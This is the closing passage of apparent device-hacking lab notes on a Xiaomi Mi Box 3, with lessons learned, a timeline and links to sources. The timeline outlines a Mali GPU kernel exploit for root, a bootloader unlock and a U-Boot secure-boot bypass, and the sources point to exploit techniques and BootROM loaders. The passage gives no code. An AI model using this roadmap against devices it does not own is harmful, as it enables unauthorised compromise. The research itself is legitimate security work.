- **Order matters in a contiguous table.** `get_partition_from_dts()` lays partitions out from offset zero. The stock 4.9 log was the only trustworthy source for the full 20-entry order; the live FDT's 17 entries and the old guessed DTSI both had the wrong order for parts of the list.
- **An empty stub can look like a hardware bug.** The HDMI output was at exactly half the expected pixel clock. The register setup, ENCP timing and EDID all looked right because the rest of the pipeline was right; the PLL multiplier was simply never programmed after the bootloader value. A `/sys` dump of the PLL registers plus the source of the function named after the PLL found it.
- **Bring-up builds lie.** The first attempt to rebuild the `dwc_otg` module appeared to succeed and even contained the right code pattern, but a checksum comparison showed the exact same `.ko` had been packed as before. Kleaf/Bazel had cached a source snapshot whose manifest did not include revisions. Deleting the kernel object directory was not enough; the Bazel output state had to be wiped to force a real recompile. Verify the bytes you boot, not the timestamp of the build directory.
- **Keep a restore path before every experiment.** The full stock dump (`once-full-20261213-043424`) and the signed OTA on a FAT32 stick were created before the first flash and were used more than once. The BCB is only a persistent hook; the backup is what makes iterating safe.

## 24. Timeline

The whole sequence from the RAM root shell at the end of Part I to a visible recovery menu at the end of Part III spans five days:

- **2026-12-12:** reconnaissance on stock Android TV 9 (PI/3934), RAM root from the Mali GPU exploit, attempts at `aml_autoscript` and USB burning mode.
- **2026-12-13:** environment-partition unlock (`lock=10100000`), full stock dump, fastboot experiments, first LineageOS recovery build, partition table discovered to come from the DTB, shared-DTB trap and signed full OTA restore.
- **2026-12-14:** unbrick work via the Amlogic maskrom and UBoot TPL, stock Android 9 restored; first USB OTG probe-order fix; U-Boot A9/UART findings.
- **2026-12-15:** secure-boot wall confirmed empirically with image format and blank-signature experiments; BL2 AMLC and BL31 AMLSECU reverse-engineering.
- **2026-12-16:** `bootm` subcommand bypass and `bcb uboot-command` discovered; first custom 5.15 kernel boot; `osd_probe` NULL and `mem_free_work` no-map fixes; partition fallback and corrected 20-entry DTSI; `adb` in recovery; HDMI PLL fix and forced modeset; minui fb remap displays the recovery menu.

## 25. Sources and archive

### Kernel, Android, and vendor

- MiCode MiTV OpenSource, branch `dangal-p-oss`: [github.com/MiCode/MiTV_OpenSource](https://github.com/MiCode/MiTV_OpenSource)
- Linux stable 4.9.113: [git.kernel.org](https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/?h=v4.9.113)
- AOSP SELinux policy, Android 9: [android.googlesource.com/platform/system/sepolicy](https://android.googlesource.com/platform/system/sepolicy/+/android-9.0.0_r36)
- Android SELinux documentation: [source.android.com/docs/security/features/selinux](https://source.android.com/docs/security/features/selinux)
- Linux LSM documentation: [kernel.org/doc/html/latest/security/lsm.html](https://www.kernel.org/doc/html/latest/security/lsm.html)
- `include/linux/lsm_hooks.h` (4.9.113): [git.kernel.org](https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/include/linux/lsm_hooks.h?h=v4.9.113)
- SELinux AVC (`security/selinux/avc.c`): [git.kernel.org](https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/security/selinux/avc.c?h=v4.9.113)
- SELinux services (`ss_initialized`, `security_compute_av`): [git.kernel.org](https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/security/selinux/ss/services.c?h=v4.9.113)
- Usermode helper (`modprobe_path`, `call_modprobe`): [git.kernel.org](https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/kernel/kmod.c?h=v4.9.113)
- Module loading (`init_module`, `finit_module`, CRCs): [git.kernel.org](https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/kernel/module.c?h=v4.9.113)
- Coredump (`core_pattern`): [git.kernel.org](https://git.kernel.org/pub/scm/linux/kernel/git/stable/linux.git/tree/fs/coredump.c?h=v4.9.113)
- `modprobe` sysctl: [kernel.org](https://www.kernel.org/doc/html/latest/admin-guide/sysctl/kernel.html#modprobe)
- DMA-API and coherence: [kernel.org](https://www.kernel.org/doc/html/latest/core-api/dma-api-howto.html)
- ARM64 KASLR: [kernel.org](https://www.kernel.org/doc/html/latest/arch/arm64/kaslr.html)
- Linaro GCC 6.3.1 2017.02: [releases.linaro.org](https://releases.linaro.org/components/toolchain/binaries/6.3-2017.02/aarch64-linux-gnu/)

### Mali / Utgard

- Prior art / original public technique: [lr-m/RIPMaliUtgard](https://github.com/lr-m/RIPMaliUtgard) (commits [`4dec3d8`](https://github.com/lr-m/RIPMaliUtgard/commit/4dec3d8783c30864a4fdc8ad1620598236bce8c4) and [`1f55bfa`](https://github.com/lr-m/RIPMaliUtgard/commit/1f55bfae18d730ba3de032392a6d9e190ff01455))
- Amlogic Utgard port used as a reference, MIT license: [Yeuoly/mitv4-utgard-lpe](https://github.com/Yeuoly/mitv4-utgard-lpe) (commit `41b84f7`)
- Amlogic `mali-driver` source showing the compiled-out validation: [Amlogic commit `7c6e2c2`](https://android.googlesource.com/kernel/amlogic-tv-modules/mali-driver/+/7c6e2c22d0cb0e39e969e39bdc0398a2c2f205d9), [android-tv-10.0.0_r0.1 r6p2](https://android.googlesource.com/kernel/amlogic-tv-modules/mali-driver/+/refs/tags/android-tv-10.0.0_r0.1/utgard/r6p2/common/mali_mem_validation.c)
- Independent Utgard import that retains the validation check: [superna9999/meson_gx_mali_450](https://github.com/superna9999/meson_gx_mali_450/blob/391322531863c8b6c719ba7f3e832afb9999ccd3/driver/src/devicedrv/mali/common/mali_mem_validation.c)
- ARM Mali Utgard driver archives (r7p0/r8p0), public mirror: [github.com/rockchip-linux/kernel](https://github.com/rockchip-linux/kernel)
- Mali-200/450 register definitions: `drivers/gpu/arm/utgard/r7p0/regs/mali_200_regs.h` in the driver tree
- Lima, reverse-engineering project for Mali-4xx: [gitlab.freedesktop.org/lima/linux](https://gitlab.freedesktop.org/lima/linux), [gitlab.freedesktop.org/lima/mesa](https://gitlab.freedesktop.org/lima/mesa)
- ARM Mali-450 TRM (DDI 0415A): [developer.arm.com/documentation/ddi0415/a](https://developer.arm.com/documentation/ddi0415/a/)
- Android ION: [LWN, "The Android ION memory allocator"](https://lwn.net/Articles/565469/)
- DMA-BUF: [kernel.org](https://www.kernel.org/doc/html/latest/driver-api/dma-buf.html)

### Exploitation references

- `modprobe_path` technique: [lkmidas.github.io](https://lkmidas.github.io/posts/20210123-linux-kernel-pwn-part-1/), [sam4k.com](https://sam4k.com/like-techniques-modprobe_path/)
- CVE-2019-2215 (binder UAF): [Project Zero](https://googleprojectzero.blogspot.com/2019/11/bad-binder-android-in-wild-exploit.html), [NVD](https://nvd.nist.gov/vuln/detail/CVE-2019-2215)
- CVE-2021-22555 (netfilter): [Google Security Research](https://google.github.io/security-research/pocs/linux/cve-2021-22555/writeup.html), [NVD](https://nvd.nist.gov/vuln/detail/CVE-2021-22555)
- CVE-2021-39698: [NVD](https://nvd.nist.gov/vuln/detail/CVE-2021-39698)
- `kptr_restrict` / `kallsyms`: [kernel.org](https://www.kernel.org/doc/html/latest/admin-guide/sysctl/kernel.html#kptr-restrict)
- Hugo: [gohugo.io](https://gohugo.io/), [page bundles](https://gohugo.io/content-management/page-bundles/)
- Mermaid (diagramming reference): [mermaid.js.org](https://mermaid.js.org/)

### BootROM, maskrom, decryption and community references

- Original Amlogic BootROM unsigned-code loader (Frederic): [frederic/amlogic-usbdl](https://github.com/frederic/amlogic-usbdl), write-up [fredericb.info](https://fredericb.info/2021/02/amlogic-usbdl-unsigned-code-loader-for-amlogic-bootrom.html)
- S905/S905X/S905W port and `memdump_efuse` payload (Raxone): [Raxone/amlogic-usbdl_s905_s905x_s905w](https://github.com/Raxone/amlogic-usbdl_s905_s905x_s905w)
- Amlogic USB download / optimus library: [superna9999/pyamlboot](https://github.com/superna9999/pyamlboot)
- Mi Box 3 (MDZ-16-AB) unbrick/TPL reference: [mrnguyen211190/mibox_firmware_unbrick](https://github.com/mrnguyen211190/mibox_firmware_unbrick)
- Amlogic `update` burning tool: [radxa/aml-flash-tool](https://github.com/radxa/aml-flash-tool)
- Amlogic AMLC/AMLSECU decryption reference (Phicomm N1 S905D): [yangfl/s905-decrypt](https://github.com/yangfl/s905-decrypt)
- HDMI BROM recovery jig reference: [tchebb/amlogic-hdmiboot-avr](https://github.com/tchebb/amlogic-hdmiboot-avr)
- Environment unlock semantics (`--unlock-only`): Nolen Johnson (LineageOS); `sabrina-unlock-v2` / `ghostlock-sabrina` reference: [oddsolutions/sabrina-unlock-v2](https://github.com/oddsolutions/sabrina-unlock-v2), [oddsolutions/ghostlock-sabrina](https://github.com/oddsolutions/ghostlock-sabrina)
- Community background: Nura wiki (`xiaomi-once` page) on A9/UART and downgrade notes; XDA threads 4194075 (A9->A8 downgrade) and 4469467 (bootloader patch); `7ji` bare-minimum Mi Box 3 USB loaders (used during early experiments); `exkc` mainline DTS notes.

### U-Boot, Amlogic and LineageOS bring-up

- LineageOS/Amlogic common kernel fork (the `once` work): [github.com/Onelots/android_kernel_amlogic_common_drivers](https://github.com/Onelots/android_kernel_amlogic_common_drivers) (branch `once-bringup`); upstream LineageOS kernel sources: [github.com/LineageOS/android_kernel_amlogic_common](https://github.com/LineageOS/android_kernel_amlogic_common)
- U-Boot documentation: [docs.u-boot.org](https://docs.u-boot.org/)
- Linux kernel documentation on reserved memory and CMA: [kernel.org/doc/html/latest/core-api/dma-api.html](https://www.kernel.org/doc/html/latest/core-api/dma-api.html)
- Linux kernel device-tree reserved-memory bindings: [kernel.org/doc/html/latest/devicetree/bindings/reserved-memory/reserved-memory.yaml](https://www.kernel.org/doc/html/latest/devicetree/bindings/reserved-memory/reserved-memory.yaml)
- Android boot image and bootloader message conventions: [source.android.com/docs/core/architecture/bootloader](https://source.android.com/docs/core/architecture/bootloader)

### Archive

- [Download the complete technical dossier](/files/mibox3-dossier-technique.md) — one file with all three parts of the lab notes: Part I covers the target, Mali primitive, SELinux analysis, address tables, final chain, dead ends, reproduction steps and log excerpts; Part II covers the bootloader environment exploit, fastboot and stock-dump workflow, shared-DTB trap, OTA/maskrom/TPL recovery; Part III adds the secure-boot analysis, U-Boot reverse engineering, BCB payload layout, partition-table port, display clock notes and the bring-up commits. Appendices include the decoded stock U-Boot environment, artifact paths and hashes, and auxiliary device-tree/audio/Wi-Fi/BT notes.

---

*All work was performed on a personally owned Mi Box 3 with the stock partitions backed up and a signed OTA restore path kept on hand. Part I was RAM-only. Part II writes the bootloader environment (with the original env and all partitions backed up) and documents the flash/OTA/maskrom restore path. Part III uses software flaws in the vendor U-Boot's command handling to bypass secure boot for the test recovery and does not forge AMLSECU signatures or modify the bootloader or environment partitions. The stock recovery partition was backed up before any recovery testing.*
